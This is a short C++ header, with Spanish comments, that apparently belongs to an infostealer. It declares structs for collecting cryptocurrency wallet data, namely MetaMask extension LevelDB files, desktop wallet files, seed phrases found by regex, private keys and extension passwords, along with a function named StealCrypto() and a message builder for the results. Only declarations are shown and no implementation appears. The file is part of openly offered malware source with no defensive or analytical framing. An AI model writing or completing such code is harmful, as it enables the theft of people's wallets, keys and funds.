#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct CryptoFile {
    std::string path;              // "Crypto/<Wallet>_...ldb" o "Crypto/Desktop/<App>/..."
    std::vector<uint8_t> data;
};

struct CryptoHit {
    std::string wallet;            // ej "MetaMask [chrome:Default]"
    std::string source;            // "extension-ldb", "desktop-file", "seed-regex", "privkey", "ext-password"
    std::string preview;           // primeros bytes / match limpio
    CryptoFile file;               // vacio si es solo match de texto
};

struct CryptoOut {
    std::string summary;
    std::vector<CryptoHit> hits;
    long nwallets = 0;
    long nseeds = 0;
    long nkeys = 0;
    long nfiles = 0;
};

CryptoOut StealCrypto();
std::string BuildCryptoMsg(const CryptoOut& c);
